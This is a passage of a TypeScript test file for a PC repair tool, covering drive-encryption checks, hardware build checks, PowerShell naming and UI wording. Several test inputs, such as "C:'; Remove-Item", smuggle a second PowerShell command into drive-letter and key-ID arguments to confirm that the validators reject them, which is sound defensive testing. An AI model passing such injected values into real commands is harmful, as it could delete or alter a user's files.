  const mac = (o: Partial<NonNullable<E.EncryptionFacts['mac']>>): E.EncCheck[] => E.encryptionChecks({ platform: 'darwin', elevated: false, mac: { filevault: 'on', percent: null, recovery: ['Local Open Directory User', 'Personal Recovery User'], activationLock: false, appleSilicon: true, t2: false, ...o } });
  must(mac({})[0].level === 'info' && mac({}).find((c) => c.id === 'filevault')?.level === 'good', 'FileVault with a personal key wrong');
  must(mac({ recovery: ['Local Open Directory User'] })[0].level === 'attention', 'FileVault with no recovery method not flagged');
  must(mac({ activationLock: true }).some((c) => c.id === 'activation-lock' && c.level === 'attention'), 'Activation Lock not flagged');
  must(mac({ filevault: 'off' }).some((c) => c.id === 'filevault' && /security chip/.test(c.message)), 'FileVault off on Apple silicon does not mention the chip');
  must(JSON.stringify(E.parseFdesetup('Encryption in progress: Percent completed = 34.2\n')) === '{"filevault":"encrypting","percent":34.2}' && E.parseFdesetup('FileVault is Off.\n').filevault === 'off', 'fdesetup read wrong');
  must(E.cryptoUserTypes('Cryptographic users for disk3s5 (2 found)\n|\n+-- EBC6C064\n|   Type: Personal Recovery User\n|\n+-- 64C0C6EB\n    Type: iCloud Recovery User\n').join('|') === 'Personal Recovery User|iCloud Recovery User', 'crypto users read wrong');
  const ls = JSON.stringify({ blockdevices: [{ name: 'nvme0n1', path: '/dev/nvme0n1', type: 'disk', children: [{ name: 'nvme0n1p1', path: '/dev/nvme0n1p1', type: 'part', fstype: 'vfat', mountpoint: '/boot/efi' }, { name: 'nvme0n1p3', path: '/dev/nvme0n1p3', type: 'part', fstype: 'crypto_LUKS', children: [{ name: 'dm_crypt-0', path: '/dev/mapper/dm_crypt-0', type: 'crypt', fstype: 'LVM2_member', children: [{ name: 'ubuntu--vg-root', type: 'lvm', mountpoint: '/' }] }] }] }, { name: 'sdb', type: 'disk', children: [{ name: 'sdb1', type: 'part', fstype: 'crypto_LUKS' }] }] });
  const luks = E.luksFromLsblk(ls);
  must(luks.length === 2 && luks[0].mount === '/' && luks[0].mapper === '/dev/mapper/dm_crypt-0' && luks[1].device === '/dev/sdb1' && luks[1].mapper === null, `LUKS read wrong: ${JSON.stringify(luks)}`);
  const lc = E.encryptionChecks({ platform: 'linux', elevated: false, linux: { luks, tpmUnlock: E.tpmLines('# x\nroot UUID=1 none tpm2-device=auto,discard\n'), crypttab: [] } });
  must(lc[0].level === 'attention' && lc.some((c) => c.id === 'tpm'), 'LUKS with TPM unlock wrong');
  must(E.isMount('C:') && !E.isMount("C:'; Remove-Item") && !E.isMount('CC:'), 'drive letters not checked');
  let threw = false;
  try {
    E.suspendCommand("C:'; x");
  } catch {
    threw = true;
  }
  must(threw && /-RebootCount 1/.test(E.suspendCommand('C:').args.join(' ')), 'pause command wrong');
  threw = false;
  try {
    E.removeAddedKeyCommand('C:', "{x}'; y");
  } catch {
    threw = true;
  }
  must(threw && /ONLY_KEY_LEFT/.test(E.removeAddedKeyCommand('C:', '{12345678-1234-1234-1234-123456789ABC}').args.join(' ')), 'removing the added key is not limited to MendKit\'s own key, or may remove the last one');
  const file = E.keyFileText({ computer: 'PC', mount: 'C:', keys: [{ id: '{1234ABCD-0000-0000-0000-000000000000}', password: '111111-222222-333333-444444-555555-666666-777777-888888' }], when: new Date() });
  must(/Key ID: 1234ABCD-0000/.test(file) && /Recovery key: 111111-/.test(file) && /\r\n/.test(file), 'the saved key file is missing the ID or key');
}

function buildJudgements(): void {
  const cases: [string, number | null][] = [['CMK32GX4M2E3200C16', 3200], ['F4-3600C16-16GVKC', 3600], ['KF560C36BBEK2-32', 6000], ['KF432C16BB/16', 3200], ['KF426C16BB/8', 2666], ['BL2K16G36C16U4B', 3600], ['F5-6000J3038F16GX2-TZ5RK', 6000], ['M378A1K43CB2-CTD', null], ['CT16G4DFRA32A', null], ['', null]];
  for (const [p, want] of cases) must(B.partNumberSpeed(p) === want, `part number ${p} read as ${B.partNumberSpeed(p)}, not ${want}`);
  const chans: [string, string, string | null][] = [['DIMM_A2', '', 'A'], ['ChannelB-DIMM0', 'BANK 2', 'B'], ['Controller0-ChannelA-DIMM0', '', '0A'], ['A1', '', 'A'], ['DIMM 0', 'P0 CHANNEL B', 'B'], ['DIMM0', 'BANK 0', null]];
  for (const [s, b, want] of chans) must(B.channelOf(s, b) === want, `slot ${s}/${b} read as channel ${B.channelOf(s, b)}`);
  const stick = (o: Partial<B.MemoryStick>): B.MemoryStick => ({ slot: 'DIMM_A2', bank: '', sizeGb: 16, speed: 2133, configured: 2133, part: 'CMK32GX4M2E3200C16', maker: 'Corsair', ...o });
  const facts = (o: Partial<B.BuildFacts>): B.BuildFacts => ({ platform: 'win32', laptop: false, memory: [stick({}), stick({ slot: 'DIMM_B2' })], slots: 4, gpus: [{ name: 'NVIDIA GeForce RTX 4070', driver: '32.0.15.6094', vendor: 'NVIDIA', error: 0, active: true, basic: false }], disks: [{ id: '0', name: 'Samsung 990', sizeGb: 1000, style: 'GPT', unallocatedGb: 0, system: true, media: 'SSD' }], devices: [], firmware: { vendor: 'AMI', version: '1.20', date: '2026-06-01', board: 'B650', boardMaker: 'ASUS' }, secureBoot: true, tpm: { present: true, version: '2.0, 0, 1.59' }, virtualization: true, activated: true, links: [{ name: 'Ethernet', speedMbps: 1000 }], ...o });
  const now = new Date('2026-12-09T12:00:00Z');
  const ids = (f: B.BuildFacts) => B.buildChecks(f, now).map((c) => `${c.id}=${c.level}`);
  const xmp = B.buildChecks(facts({}), now);
  must(xmp[0].id === 'memory-speed' && xmp[0].level === 'attention' && /XMP/.test(xmp[0].message) && !xmp.some((c) => c.level === 'problem'), `XMP off not found: ${ids(facts({}))}`);
  must(B.buildChecks(facts({ memory: [stick({ configured: 3200 }), stick({ slot: 'DIMM_B2', configured: 3200 })] }), now).every((c) => c.level === 'good'), `a well-built computer is not all good: ${ids(facts({ memory: [stick({ configured: 3200 }), stick({ slot: 'DIMM_B2', configured: 3200 })] }))}`);
  must(!B.buildChecks(facts({ laptop: true }), now).some((c) => c.id === 'memory-speed' && c.level === 'attention'), 'XMP advice given on a laptop');
  must(B.buildChecks(facts({ memory: [stick({ configured: 3200 }), stick({ slot: 'DIMM_A1', configured: 3200 })] }), now).some((c) => c.id === 'memory-channels' && c.level === 'attention'), 'two sticks on one channel not found');
  must(B.buildChecks(facts({ gpus: [{ name: 'Microsoft Basic Display Adapter', driver: '10.0', vendor: 'Microsoft', error: 0, active: true, basic: true }] }), now)[0].id === 'graphics-driver', 'missing graphics driver not found');
  const port = facts({ gpus: [{ name: 'NVIDIA GeForce RTX 4070', driver: '1', vendor: 'NVIDIA', error: 0, active: false, basic: false }, { name: 'AMD Radeon(TM) Graphics', driver: '1', vendor: 'Advanced Micro Devices, Inc.', error: 0, active: true, basic: false }] });
  must(B.buildChecks(port, now).some((c) => c.id === 'graphics-port' && c.level === 'problem'), 'monitor in the motherboard port not found');
  must(!B.buildChecks({ ...port, laptop: true }, now).some((c) => c.id === 'graphics-port'), 'a laptop\'s built-in graphics was blamed');
  const disks = B.buildChecks(facts({ disks: [{ id: '0', name: 'System', sizeGb: 1000, style: 'GPT', unallocatedGb: 500, system: true, media: 'SSD' }, { id: '1', name: 'New HDD', sizeGb: 4000, style: 'RAW', unallocatedGb: 0, system: false, media: 'HDD' }] }), now);
  must(disks.some((c) => c.id === 'drives-new') && disks.some((c) => c.id === 'drives-spare-0' && /cop/.test(c.message)), 'a new drive or unused space not found');
  const rest = B.buildChecks(facts({ devices: [{ name: 'Ethernet Controller', code: 28 }], secureBoot: false, tpm: { present: false, version: '' }, activated: false, firmware: { vendor: 'AMI', version: '0805', date: '2023-01-10', board: 'X570', boardMaker: 'ASUS' }, links: [{ name: 'Ethernet', speedMbps: 100 }], virtualization: false }), now);
  for (const [id, level] of [['devices', 'problem'], ['secure-boot', 'attention'], ['tpm', 'attention'], ['activation', 'attention'], ['firmware', 'info'], ['link-Ethernet', 'attention'], ['virtualization', 'info']]) must(rest.some((c) => c.id === id && c.level === level), `${id} not ${level}: ${rest.map((c) => `${c.id}=${c.level}`)}`);
  const udev = 'MEMORY_ARRAY_NUM_DEVICES=4\nMEMORY_DEVICE_0_PRESENT=0\nMEMORY_DEVICE_1_SIZE=17179869184\nMEMORY_DEVICE_1_SPEED_MTS=4800\nMEMORY_DEVICE_1_CONFIGURED_SPEED_MTS=4800\nMEMORY_DEVICE_1_PART_NUMBER=F5-6000J3038F16G\nMEMORY_DEVICE_1_LOCATOR=DIMM_A2\nMEMORY_DEVICE_1_MANUFACTURER=G Skill\nMEMORY_DEVICE_3_SIZE=17179869184\nMEMORY_DEVICE_3_CONFIGURED_SPEED_MTS=4800\nMEMORY_DEVICE_3_LOCATOR=DIMM_B2\n';
  const m = B.memoryFromUdev(udev)!;
  must(m.slots === 4 && m.sticks.length === 2 && m.sticks[0].sizeGb === 16 && m.sticks[0].configured === 4800 && B.partNumberSpeed(m.sticks[0].part) === 6000, `udev memory read wrong: ${JSON.stringify(m)}`);
  const dmi = 'Handle 0x0040, DMI type 17, 92 bytes\nMemory Device\n\tSize: 16 GB\n\tLocator: DIMM 0\n\tBank Locator: P0 CHANNEL A\n\tSpeed: 3200 MT/s\n\tManufacturer: Kingston\n\tPart Number: KF432C16BB/16\n\tConfigured Memory Speed: 2133 MT/s\n\nHandle 0x0041, DMI type 17, 92 bytes\nMemory Device\n\tSize: No Module Installed\n\tLocator: DIMM 1\n';
  const dm = B.memoryFromDmidecode(dmi);
  must(dm.slots === 2 && dm.sticks.length === 1 && dm.sticks[0].configured === 2133 && B.channelOf(dm.sticks[0].slot, dm.sticks[0].bank) === 'A', `dmidecode memory read wrong: ${JSON.stringify(dm)}`);
  const pci = B.lspciDevices('00:02.0 VGA compatible controller [0300]: Intel Corporation UHD Graphics 630 [8086:3e92] (rev 02)\n\tSubsystem: Dell Device [1028:085a]\n\tKernel driver in use: i915\n\tKernel modules: i915\n01:00.0 Network controller [0280]: Broadcom Inc. BCM4360 802.11ac [14e4:43a0] (rev 03)\n\tKernel modules: bcma, wl\n');
  must(pci.length === 2 && pci[0].driver === 'i915' && pci[0].name === 'Intel Corporation UHD Graphics 630' && pci[1].driver === null && pci[1].cls === 'Network controller', `lspci read wrong: ${JSON.stringify(pci)}`);
}

/**
 * PowerShell runs a built-in alias before a function of the same name (rv is Remove-Variable), so a helper
 * named like one silently does something else. No script function may share a name with a built-in alias.
 */
function powershellNames(root: string): void {
  const ALIASES = 'ac asnp cat cd chdir clc clear clhy cli clp cls clv cnsn compare copy cp cpi cpp curl cvpa dbp del diff dir dnsn ebp echo epal epcsv epsn erase etsn exsn fc fhx fl foreach ft fw gal gbp gc gcb gci gcm gcs gdr ghy gi gin gjb gl gm gmo gp gps gpv group gsn gsnp gsv gtz gu gv gwmi h history icm iex ihy ii ipal ipcsv ipmo ipsn irm ise iwmi iwr kill lp ls man md measure mi mount move mp mv nal ndr ni nmo npssc nsn nv ogv oh popd ps pushd pwd r rbp rcjb rcsn rd rdr ren ri rjb rm rmdir rmo rni rnp rp rsn rsnp rujb rv rvpa rwmi sajb sal saps sasv sbp sc scb select set shcm si sl sleep sls sort sp spjb spps spsv start stz sujb sv swmi tee trcm type wget where wjb write'.split(' ');
  const sources = ['src/main/hijackprobe.ts', 'src/main/encryptionprobe.ts', 'src/main/newbuildprobe.ts', 'src/engine/hijack.ts', 'src/engine/encryption.ts'].map((f) => fs.readFileSync(path.join(root, f), 'utf8'));
  const names = sources.flatMap((t) => [...t.matchAll(/function ([A-Za-z][\w-]*)\s*\(\$/g)].map((m) => m[1]));
  must(names.length >= 2, `no PowerShell functions found to check (${names})`);
  for (const n of names) must(!ALIASES.includes(n.toLowerCase()), `the PowerShell function ${n} has the name of a built-in alias, which runs instead of it`);
}

/** The screens ask before every change, and pass the confirmation only from inside the question. */
function screens(root: string): void {
  const read = (f: string) => fs.readFileSync(path.join(root, 'renderer', f), 'utf8');
  const html = read('index.html');
  for (const f of ['features2.js', 'hijack.js', 'encryption.js', 'newbuild.js']) must(html.indexOf(`src="${f}"`) > html.indexOf('src="app.js"'), `${f} is not loaded after app.js`);
  must(html.includes('href="features2.css"'), 'features2.css is not loaded');
  for (const [file, calls] of [['hijack.js', ['hijackFix(', 'hijackUndo(']], ['encryption.js', ['encryptionSuspend(', 'encryptionResume(', 'encryptionAddKey(', 'encryptionRemoveAddedKey(']]] as const) {
    const ui = read(file);
    for (const call of calls) {
      const at = ui.indexOf(`api.${call}`);
      must(at > 0, `${file} no longer calls api.${call}`);
      must(/confirmFirst\(/.test(ui.slice(Math.max(0, at - 700), at)), `api.${call} in ${file} is not behind a question`);
    }
  }
  const app = read('app.js');
  must(/const UNDO_EXTRAS = \[\]/.test(app) && /for \(const extra of UNDO_EXTRAS\) await extra\(view, again\)/.test(app), 'the Undo Center does not show the feature sections');
  // Plain language: no exclamation marks in what the screens say.
  for (const f of ['hijack.js', 'encryption.js', 'newbuild.js', 'features2.js']) must(!/textContent: '[^']*!'/.test(read(f)), `${f} has an exclamation mark in its text`);
}

/** No exclamation marks or blame in the plain-language text the engines write. */
function wording(root: string): void {
  for (const f of ['hijack.ts', 'encryption.ts', 'newbuild.ts']) {
    const src = fs.readFileSync(path.join(root, 'src', 'engine', f), 'utf8');
    const texts = [...src.matchAll(/(?:message|title|ok|problem): '([^']+)'/g)].map((m) => m[1]);
    must(texts.length > 10, `${f}: no messages found to check`);
    for (const t of texts) must(!/!|\byou (did|broke|caused)\b/i.test(t), `${f}: "${t}" uses an exclamation mark or blames the person`);
  }
}

export async function features2Tests(root: string): Promise<void> {
  const lists = H.loadHijackLists(path.join(root, 'definitions'));
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'mk-f2-'));
  try {
    hijackJudgements(lists);
    await hijackFixes(lists, tmp);
    hijackCommands(root, lists, tmp);
    console.log('hijacked settings: hosts, proxy, DNS, Defender, redirects, sign-in, shortcuts, certificates, SSH and cron judged; fixes and undo run on real files; every built command checked OK');
    encryptionJudgements();
    console.log('drive encryption: BitLocker, FileVault, Activation Lock and LUKS judged; key commands limited to a drive letter and MendKit\'s own key OK');
    buildJudgements();
    console.log('new build check: memory speed and channels, graphics port and driver, drives, devices, firmware and network speed judged OK');
    screens(root);
    wording(root);
    powershellNames(root);
    console.log('features2 screens: every change asks first, the Undo Center shows the new sections, the wording is plain OK');
    await features2ReviewTests(root);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
}

if (require.main === module) {
  features2Tests(path.join(__dirname, '..', '..')).catch((err) => {
    console.error(String(err?.stack ?? err));
    process.exit(1);
  });
}
